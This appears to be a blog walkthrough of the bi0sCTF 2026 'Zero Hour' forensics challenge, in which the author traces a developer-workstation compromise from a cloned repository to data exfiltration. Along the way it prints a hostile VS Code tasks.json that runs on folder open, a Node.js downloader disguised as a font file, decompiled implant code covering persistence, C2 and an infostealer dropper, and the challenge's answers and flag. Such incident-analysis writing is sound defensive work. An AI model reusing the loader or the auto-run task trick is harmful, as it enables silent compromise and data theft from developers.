---
title: "bi0sCTF 2026: Zero Hour"
description: "A walkthrough of a forensic challenge in bi0s CTF 2026"
publishDate: "2026-12-06"
tags: ["ctf", "dfir"]
section: "posts"
draft: False
coverImage:
  src: "/images/bi0sCTF/download.png"
  alt: "thumbnail"
---
# Zero Hour
> Description:<br>
>A developer's workstation has been compromised following routine development activity. Examine the provided evidence to uncover exactly what occurred on the system.<br>
**Author: m1m1**

### Q1. What is the filename of the artifact responsible for initiating the compromise?
>Format: Filename.ext

Diving into Egde's browser History, I found victim access `https://github.com/y0r111/atlas` and he download it through `git clone` comfirmed by powershell command history at `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`

```shell title="ConsoleHost_History.txt"
cd .\Documents\Projects\
git clone https://github.com/y0r111/atlas.git
```

```
atlas
├── .git
├── .vscode
│   └── tasks.json
└── assets
    └── fonts
        └── inter.woff2
```
The repository’s `.vscode/tasks.json` configures a task to run when the workspace folder opens. The task invokes Node.js on `inter.woff2`, a JavaScript file disguised as a web font. The process-creation log confirms that VS Code launched the task.

```json
{
    "EventData": {
        "Data": [
            ...
            {
                "@Name": "NewProcessName",
                "#text": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
            },
            ...
            {
                "@Name": "CommandLine",
                "#text": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -Command node C:\\Users\\kimsh\\Documents\\Projects\\atlas/assets/fonts/inter.woff2"
            },
            ...
            {
                "@Name": "ParentProcessName",
                "#text": "C:\\Users\\kimsh\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"
            },
        ]
    }
}
```
```json title="tasks.json"
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "Build",
      "type": "shell",
      "command": "node",
      "args": [
        "${workspaceFolder}/assets/fonts/inter.woff2"
      ],
      "problemMatcher": [],
      "group": {
        "kind": "build",
        "isDefault": true
      },
      "presentation": {
        "reveal": "always",
        "panel": "dedicated",
        "focus": false,
        "clear": true,
        "showReuseMessage": false
      },
      "runOptions": {
        "runOn": "folderOpen"
      }
    }
  ]
}

```
The answer for Q1 is `inter.woff2`
### Q2. What is the complete URL used by inter.woff2 to retrieve the next stage payload?

```js title="inter.woff2"
const http = require("http");
const fs = require("fs");
const path = require("path");
const os = require("os");
const { execFile } = require("child_process");

const url = "http://172.31.57.172:8000/Serv1ce.ps1";
const destination = path.join(os.tmpdir(), "Serv1ce.ps1");

http.get(url, (response) => {
    if (response.statusCode !== 200) { response.resume(); process.exitCode = 1; return; }

    const file = fs.createWriteStream(destination);
    response.pipe(file);

    file.on("finish", () => {
        file.close(() => {
            const shell = process.platform === "win32" ? "powershell.exe" : "pwsh";
            execFile(
                shell,
                ["-NoProfile", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-File", destination],
                { timeout: 20000, windowsHide: true },
                (error, stdout, stderr) => {
                    if (stdout) process.stdout.write(stdout);
                    if (stderr) process.stderr.write(stderr);
                    setTimeout(() => { try { fs.unlinkSync(destination); } catch (_) {} }, 3000);
                }
            );
        });
    });
    file.on("error", () => { process.exitCode = 1; });
}).on("error", () => { process.exitCode = 1; });
```
The script downloads `Serv1ce.ps1` to the Temp directory through `http://172.31.57.172:8000/` and launches it through PowerShell. Three seconds after the PowerShell process callback runs, the script attempts to delete the downloaded file.<br>

Answer: `http://172.31.57.172:8000/Serv1ce.ps1`

### Q3: What is the filename of the primary malicious executable introduced onto the compromised workstation?
>Format: Filename.ext

After Node.js started a second PowerShell process to run `Serv1ce.ps1`. Security Event ID 4688, record 13610, shows that this PowerShell process launched `%LOCALAPPDATA%\Temp\WindowsUpdate.exe` with the /quiet argument.

```json
{
    "EventData": {
        "Data": [
            ...
            {
                "@Name": "SubjectUserName",
                "#text": "kimsh"
            },
            {
                "@Name": "SubjectDomainName",
                "#text": "DESKTOP-DUAAKG6"
            },
            ...
            {
                "@Name": "NewProcessName",
                "#text": "C:\\Users\\kimsh\\AppData\\Local\\Temp\\WindowsUpdate.exe"
            },
            ...
            {
                "@Name": "CommandLine",
                "#text": "\"C:\\Users\\kimsh\\AppData\\Local\\Temp\\WindowsUpdate.exe\" /quiet "
            },
            ...
            {
                "@Name": "ParentProcessName",
                "#text": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
            },
            ...
        ]
    }
}
```
I loaded `WindowsUpdate.exe` into IDA and it real malware.
![ida](/images/bi0sCTF/ida.png)
Answer: `WindowsUpdate.exe`

### Q4: When was the primary malicious executable first executed (UTC)?
>Format: DD-MM-YYYY HH:MM:SS

In prefetch artifact, parse `WINDOWSUPDATE.EXE-C210D63B.pf` to `PECmd` and I got the answer is `04-12-2026 13:20:17`

### Q5: When was persistence first established (UTC) and which user account was affected?
>Format: DD-MM-YYYY HH:MM:SS_username

In `install_persistence()` function, it established persistence in `Startup` folder and registry `Software\\Microsoft\\Windows\\CurrentVersion\\Run`
```c
__int64 install_persistence()
{
  int v1; // eax
  HKEY hKey; // [rsp+30h] [rbp-50h] BYREF
  DWORD pcbBuffer; // [rsp+3Ch] [rbp-44h] BYREF
  CHAR Buffer[272]; // [rsp+40h] [rbp-40h] BYREF
  CHAR NewFileName[272]; // [rsp+150h] [rbp+D0h] BYREF
  CHAR Filename[268]; // [rsp+260h] [rbp+1E0h] BYREF

  GetModuleFileNameA(0LL, Filename, 0x104u);
  pcbBuffer = 260;
  GetUserNameA(Buffer, &pcbBuffer);
  _mingw_sprintf(
    NewFileName,
    "C:\\Users\\%s\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\WindowsUpdate.exe",
    Buffer);
  if ( CopyFileA(Filename, NewFileName, 0) )
  {
    if ( RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, 2u, &hKey) )
    {
      return 0LL;
    }
    else
    {
      v1 = strlen(Filename);
      RegSetValueExA(hKey, "WindowsUpdate", 0, 1u, (const BYTE *)Filename, v1 + 1);
      RegCloseKey(hKey);
      log_msg("Persistence installed");
      return 1LL;
    }
  }
  else
  {
    log_msg("Failed to copy to startup folder");
    return 0LL;
  }
}
```
MFT record 178080 shows that the copy of `WindowsUpdate.exe` in Startup folder was created on `2026-12-04T13:20:17`. The kimsh’s `NTUSER.DAT` also contains a WindowsUpdate value under `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` that points to the executable in `%LOCALAPPDATA%\Temp`.
![image](/images/bi0sCTF/mft.png)
![image](/images/bi0sCTF/run_registry.png)
The answer is `04-12-2026 13:20:17_kimsh`

### Q6. What is the IP address and port of the primary c2 server?
>Format: ip:port

```c
__int64 __fastcall connect_to_c2(SOCKET *p_s)
{
  sockaddr name; // [rsp+20h] [rbp-60h] BYREF
  WSAData lpWSAData_; // [rsp+30h] [rbp-50h] BYREF

  if ( WSAStartup(0x202u, &lpWSAData_) )
    return 0LL;
  name.sa_family = 2;
  *(_WORD *)name.sa_data = htons(8080u);
  *(_DWORD *)&name.sa_data[2] = inet_addr("172.31.57.172");
  *p_s = socket(2, 1, 6);
  if ( *p_s == -1LL )
    return 0LL;
  if ( connect(*p_s, &name, 16) != -1 )
    return 1LL;
  closesocket(*p_s);
  return 0LL;
}
```
Inspect `connect_to_c2()` function the answer is `172.31.57.172:8080`

### Q7. What is the encryption key used for C2 communication?
>Format: Complete encryption key (case-sensitive)

```c
__int64 __fastcall init_crypto(_QWORD *a1)
{
  __int64 result; // rax

  memcpy(a1, "BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA", 0x20uLL);
  result = EVP_CIPHER_CTX_new();
  a1[4] = result;
  return result;
}
```
The `init_crypto()` function sets up an encryption state by copying a 32-byte key `BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA` into the beginning of the struct a1, and then creates a new OpenSSL cipher context `EVP_CIPHER_CTX_new()` and saves its pointer right after the key at a1[4].<br>
Then used this key for `decrypt_data` function.
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[4096]; // [rsp+20h] [rbp-60h] BYREF
  char Str1[4104]; // [rsp+1020h] [rbp+FA0h] BYREF
  SOCKET s; // [rsp+2028h] [rbp+1FA8h] BYREF
  __int64 a2[5]; // [rsp+2030h] [rbp+1FB0h] BYREF
  int n15; // [rsp+205Ch] [rbp+1FDCh]

  _main();
  CoInitialize(0LL);
  init_crypto(a2);
  install_persistence();
  while ( 1 )
  {
    while ( !(unsigned int)connect_to_c2(&s) )
      Sleep(0x1388u);
    while ( 1 )
    {
      memset(buf, 0, sizeof(buf));
      n15 = recv(s, buf, 4096, 0);
      if ( n15 <= 0 )
        break;
      if ( (unsigned int)decrypt_data((__int64)a2, buf, n15, (__int64)Str1) )
      {
        Str1[strcspn(Str1, "\n")] = 0;
        if ( !strcmp(Str1, "DROP_INFOSTEALER") )
          drop_and_run_infostealer(s, (__int64)a2);
        else
          execute_command(s, (__int64)a2, Str1);
      }
    }
    closesocket(s);
    Sleep(0x3E8u);
  }
}
```
Answer: `BytJrBVgxE90Qv40ifSnuO0OjIwU1kCA`

### Q8: What system commands were executed by the attacker, in chronological order?
>Format: command1,command2,command3,..

```c
int __fastcall execute_command(SOCKET s, __int64 a2, const char *Str1)
{
  int v3; // r8d
  char buf[4096]; // [rsp+20h] [rbp-60h] BYREF
  char Buffer[4096]; // [rsp+1020h] [rbp+FA0h] BYREF
  CHAR CmdLine[1028]; // [rsp+2020h] [rbp+1FA0h] BYREF
  int len; // [rsp+2424h] [rbp+23A4h]
  FILE *Stream; // [rsp+2428h] [rbp+23A8h]

  _mingw_sprintf(CmdLine, "cmd.exe /c \"%s\" > c:\\temp\\cmd_out.txt 2>&1", Str1);
  WinExec(CmdLine, 0);
  Sleep(0x1F4u);
  memset(Buffer, 0, sizeof(Buffer));
  Stream = fopen("c:\\temp\\cmd_out.txt", "r");
  if ( Stream )
  {
    fread(Buffer, 1uLL, 0xFFFuLL, Stream);
    fclose(Stream);
    remove("c:\\temp\\cmd_out.txt");
  }
  else
  {
    strcpy(Buffer, "Command executed.");
  }
  v3 = strlen(Buffer);
  len = encrypt_data(a2, (__int64)Buffer, v3, buf);
  return send(s, buf, len, 0);
}
```
The function `execute_command()` revealed that command executed will be write into `c:\\temp\\cmd_out.txt`<br>
Search for event id `4688` related to `cmd_out`
![command](/images/bi0sCTF/command.png)
Answer: `whoami,ipconfig,dir,netstat`

### Q9: Provide the absolute path of the file used to store the results of the attacker's system reconnaissance.
>Format: C:\Folder\Subfolder\Filename.ext

Answer: `C:\temp\cmd_out.txt`

### Q10: When was the secondary malicious executable first executed (UTC)?
>Format: DD-MM-YYYY HH:MM:SS

In `drop_and_run_infostealer()` function, it downloaded `WarFault.exe` and dropped it in `C:\Users\%s\AppData\Local\Temp\` then executed it
```c
int __fastcall drop_and_run_infostealer(SOCKET s, __int64 a2)
{
  int v2; // r8d
  char buf[4096]; // [rsp+30h] [rbp-50h] BYREF
  CHAR FileName[268]; // [rsp+1030h] [rbp+FB0h] BYREF
  DWORD pcbBuffer; // [rsp+113Ch] [rbp+10BCh] BYREF
  CHAR Buffer[260]; // [rsp+1140h] [rbp+10C0h] BYREF
  int len; // [rsp+1244h] [rbp+11C4h]
  char *Infostealer_downloaded_and_executed._n; // [rsp+1248h] [rbp+11C8h]

  pcbBuffer = 260;
  GetUserNameA(Buffer, &pcbBuffer);
  _mingw_sprintf(FileName, "C:\\Users\\%s\\AppData\\Local\\Temp\\WarFault.exe", Buffer);
  DeleteFileA(FileName);
  if ( download_file("http://172.31.57.172:8000/WarFault.exe", FileName) )
  {
    ShellExecuteA(0LL, "open", FileName, 0LL, 0LL, 0);
    Infostealer_downloaded_and_executed._n = "Infostealer downloaded and executed.\n";
  }
  else
  {
    Infostealer_downloaded_and_executed._n = "Failed to download infostealer.\n";
  }
  v2 = strlen(Infostealer_downloaded_and_executed._n);
  len = encrypt_data(a2, (__int64)Infostealer_downloaded_and_executed._n, v2, buf);
  return send(s, buf, len, 0);
}
```
Parse `\Windows\Prefetch\WARFAULT.EXE-4C9A2E13.pf` into PECmd then the answer is `04-12-2026 13:20:54`

### Q11: What is the absolute filesystem path of the executable responsible for unauthorized data collection?
>Format: C:\Folder\Subfolder\Filename.ext 

Answer: `C:\Users\kimsh\AppData\Local\Temp\WarFault.exe`

### Q12: What is the full path of the file prepared for data exfiltration
>Format: C:\Folder\Subfolder\Filename.ext

![prefetch](/images/bi0sCTF/collect.png)
Looking at PECmd's result of `WARFAULT.EXE-4C9A2E13.pf` it referenced to lots of user files. This revealed data exfiltration activity.
![image](/images/bi0sCTF/7z.png)
The result of PECmd of `7Z.EXE-E3EC114E.pf` shows it reference to `c:\temp\data.zip`. I also found command in event log

```
...
103: \VOLUME{01dcfd03aec700fa-3eaee8cd}\TEMP\DATA.ZIP (Keyword: True)
...
```
```
C:\Windows\System32\cmd.exe C:\Windows\system32\cmd.exe /c powershell -command "&amp; 'C:\Program Files\7-Zip\7z.exe' a 'C:\Temp\data.zip' 'C:\Temp\browser_data'"
```
Answer: `C:\Temp\data.zip`

### Q13: What is the destination IP address and port used for data exfiltration?
>Format: ip:port

In Security event log, it recorded `warfault.exe` create connection to `192.168.1.42:5418`
```json
{
    "EventData": {
        "Data": [
            {
                "@Name": "ProcessID",
                "#text": "9120"
            },
            {
                "@Name": "Application",
                "#text": "\\device\\harddiskvolume2\\users\\kimsh\\appdata\\local\\temp\\warfault.exe"
            },
            {
                "@Name": "Direction",
                "#text": "%%14593"
            },
            {
                "@Name": "SourceAddress",
                "#text": "10.0.2.15"
            },
            {
                "@Name": "SourcePort",
                "#text": "49820"
            },
            {
                "@Name": "DestAddress",
                "#text": "192.168.1.42"
            },
            {
                "@Name": "DestPort",
                "#text": "5418"
            },
            {
                "@Name": "Protocol",
                "#text": "6"
            },
            {
                "@Name": "FilterRTID",
                "#text": "67539"
            },
            {
                "@Name": "LayerName",
                "#text": "%%14611"
            },
            {
                "@Name": "LayerRTID",
                "#text": "48"
            },
            {
                "@Name": "RemoteUserID",
                "#text": "S-1-0-0"
            },
            {
                "@Name": "RemoteMachineID",
                "#text": "S-1-0-0"
            }
        ]
    }
}
```
Answer: `192.168.1.42:5418`

### Q14: How many unique malicious executables were executed during the compromise?
>Format: number of executable

Answer: 2<br>

All answers are correct!<br>
Flag: `bi0sctf{1nv3st1gat110n_r3v3al3d_th3_truth_gg5_829471}`